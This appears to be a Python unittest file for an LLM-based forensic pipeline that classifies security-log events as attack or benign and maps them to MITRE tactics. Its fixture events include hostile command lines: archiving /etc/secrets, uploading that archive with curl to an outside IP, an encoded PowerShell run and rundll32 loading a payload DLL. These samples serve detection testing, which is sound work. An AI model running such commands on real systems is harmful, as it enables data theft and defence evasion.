from __future__ import annotations

import json
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from submission_agent.config import PipelineConfig, RuntimeEnv
from submission_agent.env import EntityCluster, ScenarioEntityGraph
from submission_agent.llm import (
    BudgetTracker,
    LLMResponse,
    OpenAICompatClient,
    StructuredCallResult,
)
from submission_agent.orchestration import (
    END,
    CausalLinkClaim,
    InvestigationLedger,
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
    StateGraph,
    TriageOutcome,
    aggregate_voted_tactics,
    build_deterministic_tactics,
)
from submission_agent.orchestration.nodes import (
    adjudicate_node,
    blindspot_audit_node,
    build_env_node,
    select_deterministic_clusters,
)
from submission_agent.orchestration.nodes.ta_attribute import build_ta_candidate_pool, ta_attribute_node
from submission_agent.orchestration.ta_calibrator import select_diverse_evidence
from submission_agent.schema import CandidateHit, NormalizedEvent, ScenarioPrediction
from submission_agent.tools import EvidenceBasket, ForensicToolbox


def _make_mock_state(
    *,
    graph: ScenarioEntityGraph,
    clusters: list[EntityCluster],
    scenario_deadline: float | None = None,
) -> InvestigationState:
    cfg = PipelineConfig.load()
    env = RuntimeEnv(
        answer_path="",
        data_path="",
        openai_base_url="http://localhost:9999/v1",
        openai_api_key="dummy",
        openai_models=["deepseek-v4.1-flash", "glm-5.3", "hy4"],
    )
    budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
    client = OpenAICompatClient(base_url=env.openai_base_url, api_key="dummy", budget=budget, max_retries=0)
    graph.clusters = clusters
    graph.cluster_by_id = {c.cluster_id: c for c in clusters}
    ctx = ScenarioRunContext(
        scenario_name=graph.scenario_name,
        index_path=Path("Label_Index.json"),
        data_dir=Path("data"),
        config=cfg,
        runtime_env=env,
        budget=budget,
        llm_client=client,
        scenario_budget_cny=1.0,
        scenario_deadline=scenario_deadline or (time.monotonic() + 300.0),
        prebuilt_graph=graph,
    )
    state = InvestigationState(ctx=ctx)
    state.graph = graph
    state.basket = EvidenceBasket(graph)
    state.basket.register_visible_clusters([c.cluster_id for c in clusters], is_initial=True)
    state.toolbox = ForensicToolbox(graph, state.basket)
    from submission_agent.llm import ModelRouter

    state.router = ModelRouter(client=client, config=cfg, available_models=env.openai_models)
    state.can_use_llm = True
    state.rem_budget = 1.0
    state.scenario_deadline = ctx.scenario_deadline
    return state


class TestOrchestrationAndTA(unittest.TestCase):
    def test_state_graph_abort_routes_to_fallback(self) -> None:
        g: StateGraph[dict[str, object]] = StateGraph()
        g.add_node("n1", lambda s: {**s, "steps": [*s["steps"], "n1"]})
        g.add_node("n2", lambda s: {**s, "steps": [*s["steps"], "n2"]})
        g.add_node("fb", lambda s: {**s, "steps": [*s["steps"], "fb"]})
        g.set_entry_point("n1")
        g.set_fallback_node("fb")
        g.add_edge("n1", "n2")
        g.add_edge("n2", "fb")
        g.add_edge("fb", END)

        res = g.run({"steps": []}, should_abort=lambda _s, node: node == "n2")
        self.assertTrue(res.aborted_to_fallback)
        self.assertEqual(res.state["steps"], ["n1", "fb"])

    def test_ledger_causal_links_and_periodic_deterministic_filter(self) -> None:
        ledger = InvestigationLedger()
        ledger.add_causal_link(
            CausalLinkClaim(src_host="WKS-01.corp.local", dst_host="SRV-01.corp.local", link_type="winrm", indicator="5985")
        )
        self.assertIn(("wks-01", "srv-01"), ledger.linked_host_pairs())

        graph = ScenarioEntityGraph("periodic-test")
        c_per = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=1.0,
            end_ts=10.0,
            score=5.0,
            event_ids=["p1"],
            core_witness_ids=["p1"],
            max_rule_score=0.86,
            cadence_tag="PERIODIC_BG",
        )
        graph.clusters = [c_per]
        self.assertEqual(select_deterministic_clusters(graph), [])

    def test_build_env_strong_backfill_protects_tail_stratified_slots(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            data_dir = root / "data"
            data_dir.mkdir()
            idx_path = root / "Label_Index.json"
            idx_path.write_text("{}", encoding="utf-8")

            graph = ScenarioEntityGraph("backfill-test")
            clusters = []
            for i in range(1, 81):
                cid = f"C{i:03d}"
                pid = f"p-{i}"
                graph.events[pid] = NormalizedEvent(
                    physical_id=pid,
                    filepath="data/H/ecar.json",
                    linenumber=i,
                    source_type="ecar",
                    host="h1",
                    timestamp=1700000000.0 + i,
                    event_type="eCAR:PROCESS:CREATE",
                    action="CREATE",
                    image_path=f"/bin/tool{i}",
                )
                clusters.append(
                    EntityCluster(
                        cluster_id=cid,
                        hosts=["h1"],
                        start_ts=1700000000.0 + i,
                        end_ts=1700000001.0 + i,
                        score=10.0 - i * 0.05,
                        event_ids=[pid],
                        core_witness_ids=[pid],
                        max_rule_score=0.95 if i == 78 else 0.0,
                        modalities=["ecar"],
                    )
                )
            graph.clusters = clusters
            graph.cluster_by_id = {c.cluster_id: c for c in clusters}

            cfg = PipelineConfig.load()
            cfg.enable_llm = False
            env = RuntimeEnv("", "", "", "", [])
            budget = BudgetTracker(max_budget_cny=0.0, total_time_limit_seconds=600.0)
            ctx = ScenarioRunContext(
                scenario_name="backfill-test",
                index_path=idx_path,
                data_dir=data_dir,
                config=cfg,
                runtime_env=env,
                budget=budget,
                llm_client=None,
                scenario_budget_cny=0.0,
                prebuilt_graph=graph,
            )
            state = InvestigationState(ctx=ctx)
            with mock.patch.object(graph, "select_stratified_clusters", return_value=list(clusters[:75])):
                build_env_node(state)
            init_ids = [c.cluster_id for c in state.initial_clusters]
            self.assertIn("C078", init_ids)
            for tail_id in [f"C{i:03d}" for i in range(51, 76)]:
                self.assertIn(tail_id, init_ids)

    def test_blindspot_audit_benign_exit_and_escalation(self) -> None:
        graph = ScenarioEntityGraph("bs-test")
        ev = NormalizedEvent(
            physical_id="raw-1",
            filepath="data/LNX/ecar.json",
            linenumber=1,
            source_type="ecar",
            host="lnx-01",
            timestamp=1704100000.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/usr/bin/tar",
            command_line="tar -czf /tmp/loot.tgz /etc/secrets",
        )
        graph.events["raw-1"] = ev
        graph.store.add_event(ev)
        graph.store.finalize()
        state = _make_mock_state(graph=graph, clusters=[])
        dummy_resp = LLMResponse(content="{}", model="deepseek-v4.1-flash", reasoning_effort="low", prompt_tokens=10, completion_tokens=10, cost_cny=0.001)

        with mock.patch.object(
            state.router,
            "call_structured",
            return_value=StructuredCallResult(
                ok=True,
                data={"action": "finalize", "verdict": "benign", "confidence": 0.92},
                response=dummy_resp,
                model="deepseek-v4.1-flash",
                cost_cny=0.001,
            ),
        ):
            blindspot_audit_node(state)
            self.assertFalse(state.blindspot_escalated)
            self.assertIsNotNone(state.final_prediction)
            assert state.final_prediction is not None
            self.assertEqual(state.final_prediction.physical_id_set, [])

        state2 = _make_mock_state(graph=graph, clusters=[])
        ev2 = NormalizedEvent(
            physical_id="raw-2",
            filepath="data/LNX/ecar.json",
            linenumber=2,
            source_type="ecar",
            host="lnx-01",
            timestamp=1704100010.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/usr/bin/curl",
            command_line="curl -T /tmp/loot.tgz http://198.51.100.5/u",
        )
        graph.events["raw-2"] = ev2
        graph.store.add_event(ev2)
        graph.store.finalize()
        a1 = state2.basket.register_event("raw-1")
        a2 = state2.basket.register_event("raw-2")
        with mock.patch.object(
            state2.router,
            "call_structured",
            return_value=StructuredCallResult(
                ok=True,
                data={
                    "action": "finalize",
                    "verdict": "attack",
                    "include_event_aliases": [a1, a2],
                    "attack_summary": "LOTL archive and exfil",
                    "confidence": 0.90,
                },
                response=dummy_resp,
                model="deepseek-v4.1-flash",
                cost_cny=0.001,
            ),
        ):
            blindspot_audit_node(state2)
            self.assertTrue(state2.blindspot_escalated)
            self.assertEqual(set(state2.blindspot_lead_pids), {"raw-1", "raw-2"})

    def test_adjudicate_strict_grounding_and_benign_dispute_supermajority(self) -> None:
        graph = ScenarioEntityGraph("adj-test")
        graph.events["p1"] = NormalizedEvent(
            physical_id="p1",
            filepath="data/H1/ecar.json",
            linenumber=1,
            source_type="ecar",
            host="h1",
            timestamp=1704100000.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/tmp/bad",
        )
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=1704100000.0,
            end_ts=1704100005.0,
            score=4.0,
            event_ids=["p1"],
            core_witness_ids=["p1"],
            max_rule_score=0.80,
        )
        state = _make_mock_state(graph=graph, clusters=[c1])
        state.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c1], confidence=0.8)
        dummy_resp = LLMResponse(content="{}", model="deepseek-v4.1-flash", reasoning_effort="low", prompt_tokens=10, completion_tokens=10, cost_cny=0.001)

        with mock.patch.object(
            state.router,
            "call_structured",
            side_effect=[
                StructuredCallResult(ok=True, data={"verdict": "attack", "confirmed_clusters": []}, response=dummy_resp),
                StructuredCallResult(ok=True, data={"verdict": "benign"}, response=dummy_resp),
                StructuredCallResult(ok=True, data={"verdict": "benign"}, response=dummy_resp),
            ],
        ):
            adjudicate_node(state)
            self.assertEqual(state.final_confirmed_ids, [])
            self.assertEqual(state.mode, "adjudicator_benign")

        state_disp = _make_mock_state(graph=graph, clusters=[c1])
        state_disp.triage = TriageOutcome(status="attack", attack_votes=2, benign_votes=2, total_valid=4, consensus_clusters=[c1])
        state_disp.proposal = InvestigationProposal(verdict="benign", confidence=0.85)
        with mock.patch.object(
            state_disp.router,
            "call_structured",
            side_effect=[
                StructuredCallResult(ok=True, data={"verdict": "attack", "confirmed_clusters": ["C001"]}, response=dummy_resp),
                StructuredCallResult(ok=True, data={"verdict": "benign"}, response=dummy_resp),
                StructuredCallResult(ok=True, data={"verdict": "benign"}, response=dummy_resp),
                StructuredCallResult(ok=True, data={"verdict": "benign"}, response=dummy_resp),
            ],
        ):
            adjudicate_node(state_disp)
            self.assertEqual(state_disp.final_confirmed_ids, [])
            self.assertEqual(state_disp.mode, "adjudicator_benign")

    def test_adjudicate_zero_anchor_blind_mode_with_baseline(self) -> None:
        graph = ScenarioEntityGraph("blind-adj-test")
        graph.events["p1"] = NormalizedEvent(
            physical_id="p1",
            filepath="data/H1/ecar.json",
            linenumber=1,
            source_type="ecar",
            host="h1",
            timestamp=1704100000.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path=r"C:\Tools\admin.exe",
        )
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=1704100000.0,
            end_ts=1704100005.0,
            score=3.5,
            event_ids=["p1"],
            core_witness_ids=["p1"],
            max_rule_score=0.0,
        )
        state = _make_mock_state(graph=graph, clusters=[c1])
        state.proposal = InvestigationProposal(
            verdict="attack",
            confirmed_clusters=[c1],
            attack_summary="Investigator speculated malicious admin tool",
            confidence=0.8,
        )
        dummy_resp = LLMResponse(content="{}", model="glm-5.3", reasoning_effort="low", prompt_tokens=10, completion_tokens=10, cost_cny=0.001)
        captured: list[str] = []

        def _fake_call(**kwargs: object) -> StructuredCallResult:
            msgs = kwargs.get("messages")
            if isinstance(msgs, list) and len(msgs) >= 2:
                captured.append(str(msgs[1].get("content", "")))
            return StructuredCallResult(
                ok=True,
                data={"action": "verdict", "verdict": "benign", "objections": ["routine admin tool"]},
                response=dummy_resp,
                model="glm-5.3",
                cost_cny=0.001,
            )

        with mock.patch.object(state.router, "call_structured", side_effect=_fake_call):
            adjudicate_node(state)
            self.assertEqual(state.mode, "adjudicator_benign")
            self.assertTrue(captured)
            self.assertIn("<BASELINE_STATS>", captured[0])
            self.assertIn("no high-confidence rule anchor", captured[0])
            self.assertIs(state.adjudicate_meta["zero_anchor_blind"], True)
            self.assertIn("Investigator speculated malicious admin tool", captured[0])

    def test_ta_primary_secondary_split_and_borda_diversity(self) -> None:
        events = {
            "p1": NormalizedEvent(
                physical_id="p1",
                filepath="data/H1/ecar.json",
                linenumber=1,
                source_type="ecar",
                host="h1",
                timestamp=100.0,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                command_line="powershell.exe -enc AAAA",
            ),
            "p2": NormalizedEvent(
                physical_id="p2",
                filepath="data/H1/sysmon.xml",
                linenumber=1,
                source_type="sysmon",
                host="h1",
                timestamp=200.0,
                event_type="Sysmon:1",
                action="1",
                image_path="C:\\Windows\\System32\\rundll32.exe",
                command_line="rundll32.exe C:\\Users\\Public\\payload.dll,Run",
            ),
            "p3": NormalizedEvent(
                physical_id="p3",
                filepath="data/H1/ecar.json",
                linenumber=2,
                source_type="ecar",
                host="h1",
                timestamp=300.0,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                command_line="makecab C:\\secret.docx C:\\temp\\s.cab",
            ),
        }
        hits = {
            "p1": [
                CandidateHit(
                    physical_id="p1",
                    detector="universal_rules",
                    rule_id="EXEC_PS_ENC",
                    score=0.92,
                    tactics=("TA0002", "TA0003"),
                )
            ]
        }
        det_bare_enc = build_deterministic_tactics(["p1", "p3"], events_by_id=events, rule_hits_by_id=hits)
        self.assertIn("TA0002", det_bare_enc)
        self.assertNotIn("TA0005", det_bare_enc)
        det = build_deterministic_tactics(["p1", "p2", "p3"], events_by_id=events, rule_hits_by_id=hits)
        self.assertIn("TA0002", det)
        self.assertIn("TA0005", det)
        self.assertEqual(det["TA0005"], ["p2"])
        self.assertNotIn("TA0003", det)
        self.assertIn("TA0009", det)
        self.assertEqual(det["TA0009"], ["p3"])

        voted = aggregate_voted_tactics(
            [
                [{"ta": "TA0002", "confidence": 0.9, "evidence_aliases": ["E1", "E2"]}],
                [{"ta": "TA0002", "confidence": 0.9, "evidence_aliases": ["E1", "E2"]}],
                [{"ta": "TA0002", "confidence": 0.9, "evidence_aliases": ["E1", "E2"]}],
            ],
            alias_to_pid={"E1": "p1", "E2": "p2", "E3": "p3"},
            confirmed_ids=["p1", "p2", "p3"],
            events_by_id=events,
            rule_hits_by_id=hits,
            ta_evidence_limit=3,
        )
        self.assertIn("TA0002", voted)
        self.assertIn("p1", voted["TA0002"])
        self.assertIn("p2", voted["TA0002"])

    def test_ta_grounding_survives_the_physical_cap_and_provider_failure(self) -> None:
        graph = ScenarioEntityGraph("ta-scope")
        submitted = [f"record-{i}" for i in range(260)]
        support = ["uncapped", "accepted-extra", "ambient-rule"]
        noise = ["bystander", "excluded", "not-indexed", "pruned-host", "other-cluster"]
        for i, pid in enumerate(submitted + support + noise, 1):
            graph.events[pid] = NormalizedEvent(pid, "events.log", i, "audit", host="host")
        graph.events["pruned-host"].host = "other"
        graph.rule_hits_by_id["uncapped"] = [
            CandidateHit("uncapped", "unit", "CREDENTIAL_ACCESS", 0.90, ("TA0006",)),
            CandidateHit("uncapped", "unit", "DISABLE_AUDIT", 0.92, ("TA0112",)),
        ]
        graph.rule_hits_by_id["ambient-rule"] = [
            CandidateHit("ambient-rule", "unit", "ESTABLISH_PERSISTENCE", 0.91, ("TA0003",))
        ]
        core = submitted + ["uncapped", "excluded", "not-indexed", "index-only", "pruned-host"]
        ambient = ["bystander", "ambient-rule"]
        attack = EntityCluster("C001", ["host"], 1.0, 2.0, 5.0, event_ids=core + ambient,
                               core_witness_ids=core, ambient_ids=ambient)
        other = EntityCluster("C002", ["host"], 1.0, 2.0, 3.0, event_ids=["other-cluster"])
        state = _make_mock_state(graph=graph, clusters=[attack, other])
        state.final_clusters = [attack]
        state.final_confirmed_ids = submitted.copy()
        state.expanded_extra = ["accepted-extra", "index-only"]
        state.excluded_pids = {"excluded"}
        state.cohesion_pruned_hosts = ["other"]
        state.checkpoint_prediction = ScenarioPrediction(
            {"TA0009": ["other-cluster", "accepted-extra", "not-indexed"]}, ["accepted-extra"]
        )
        with tempfile.TemporaryDirectory() as tmp:
            state.ctx.index_path = Path(tmp) / "Label_Index.json"
            indexed = {*graph.events, "index-only"} - {"not-indexed"}
            state.ctx.index_path.write_text(json.dumps(dict.fromkeys(indexed, {})), encoding="utf-8")
            self.assertEqual(set(build_ta_candidate_pool(state)), set(submitted + support))
            graph.index_path = state.ctx.index_path
            state.ctx.index_path = Path(tmp) / "missing-index.json"
            with mock.patch.object(state.router, "call_structured",
                                   return_value=StructuredCallResult(ok=False, error="provider unavailable")):
                ta_attribute_node(state)
            self.assertEqual(state.final_confirmed_ids, submitted)
            self.assertEqual(state.ta_map["TA0006"], ["uncapped"])
            self.assertEqual(state.ta_map["TA0112"], ["uncapped"])
            self.assertEqual(state.ta_map["TA0003"], ["ambient-rule"])
            self.assertEqual(state.ta_map["TA0009"], ["accepted-extra"])
            self.assertEqual(state.node_outcomes["ta_attribute"], "provider_failed")
            state.final_prediction = ScenarioPrediction({}, [])
            ta_attribute_node(state)
            self.assertEqual(state.ta_map, {})

    def test_ta_two_votes_and_strong_zero_vote_anchors(self) -> None:
        events = {pid: NormalizedEvent(pid, "events.log", i, "audit")
                  for i, pid in enumerate(("voted", "strong", "weak", "single-rule"), 1)}
        hits = {
            "voted": [CandidateHit("voted", "unit", "PRIMARY", 0.82, ("TA0007", "TA0011"))],
            "strong": [CandidateHit("strong", "unit", "PRIMARY_STRONG", 0.88, ("TA0006", "TA0112"))],
            "weak": [CandidateHit("weak", "unit", "EVASION_DLL_STAGING_SYSTEM", 0.87, ("TA0005", "TA0002"))],
            "single-rule": [CandidateHit("single-rule", "unit", "COLLECTION", 0.87, ("TA0009",))],
        }
        kwargs = dict(alias_to_pid={"E1": "voted"}, confirmed_ids=list(events),
                      events_by_id=events, rule_hits_by_id=hits)
        single = [{"ta": "TA0007", "confidence": 0.73, "evidence_aliases": ["E1"]}]
        self.assertEqual(aggregate_voted_tactics([single, []], **kwargs)["TA0007"], ["voted"])
        zero = aggregate_voted_tactics([[], [], []], **kwargs)
        self.assertEqual(zero, {"TA0006": ["strong"], "TA0009": ["single-rule"]})
        weak_only = aggregate_voted_tactics([[], [], []], alias_to_pid={}, confirmed_ids=["weak"],
                                            events_by_id=events, rule_hits_by_id=hits)
        self.assertNotIn("TA0005", weak_only)

    def test_ta_anchor_and_independent_actions_outrank_equivalent_copies(self) -> None:
        events = {
            pid: NormalizedEvent(pid, "events.log", i, source, timestamp=100.0, host="host",
                                 event_type=kind, image_path=image)
            for i, (pid, source, kind, image) in enumerate([
                ("copy", "sysmon", "Sysmon:1", "tool.exe"),
                ("anchor", "ecar", "eCAR:PROCESS:CREATE", "tool.exe"),
                ("distant", "audit", "auditd:EXECVE", "lookup"),
                ("registry", "sysmon", "Sysmon:13", "registry.exe"),
            ], 1)
        }
        chosen = select_diverse_evidence(
            ["copy", "anchor", "copy"], fallback_pool=["distant", "registry"], preferred_ids=set(events),
            anchor_ids={"anchor"}, events_by_id=events,
            pid_to_cluster={"anchor": "C001", "copy": "C001", "distant": "C002", "registry": "C003"},
            limit=12,
        )
        self.assertEqual(chosen[0], "anchor")
        self.assertEqual(set(chosen), {"anchor", "registry", "distant"})

    def test_ta_panel_alternates_drafts_and_funds_each_slot_before_launch(self) -> None:
        graph = ScenarioEntityGraph("ta-panel")
        graph.events["record"] = NormalizedEvent("record", "events.log", 1, "audit")
        attack = EntityCluster("C001", ["host"], 1.0, 2.0, 4.0, event_ids=["record"])
        state = _make_mock_state(graph=graph, clusters=[attack])
        state.final_confirmed_ids = ["record"]
        state.final_clusters = [attack]
        state.basket.register_event("not-displayed")
        alias = state.basket.register_event("record")
        state.proposal = InvestigationProposal(
            verdict="attack", confirmed_clusters=[attack],
            draft_tactics=[{"ta": "TA0006", "evidence_aliases": [alias]}],
        )
        votes = [{"ta": "TA0006", "confidence": 0.9, "evidence_aliases": [alias]}]
        calls: list[tuple[str, str, bool, set[str], float]] = []

        def capture(*, model: str, messages: list[dict[str, str]], effort_override: str,
                    valid_aliases: set[str], scenario_budget_remaining_cny: float, **_kw: object) -> StructuredCallResult:
            calls.append((model, effort_override, "Draft tactics from investigation" in messages[1]["content"],
                          valid_aliases, scenario_budget_remaining_cny))
            return StructuredCallResult(ok=True, data={"tactics": votes}, model=model,
                                        response=LLMResponse("{}", model, "low", 10, 10, 0.001), cost_cny=0.001)

        with mock.patch.object(state.router, "call_structured", side_effect=capture):
            ta_attribute_node(state)
        self.assertCountEqual(
            [(m, draft) for m, _, draft, _, _ in calls],
            [("deepseek-v4.1-flash", True), ("glm-5.3", False), ("hy4", True),
             ("deepseek-v4.1-flash", False), ("deepseek-v4.1-flash", True)],
        )
        self.assertTrue(all(eff == "low" and valid == {alias} and cap > 0 for _, eff, _, valid, cap in calls))
        self.assertAlmostEqual(sum(cap for _, _, _, _, cap in calls), 1.0)
        self.assertAlmostEqual(state.remaining_budget(), 0.995)


if __name__ == "__main__":
    unittest.main()
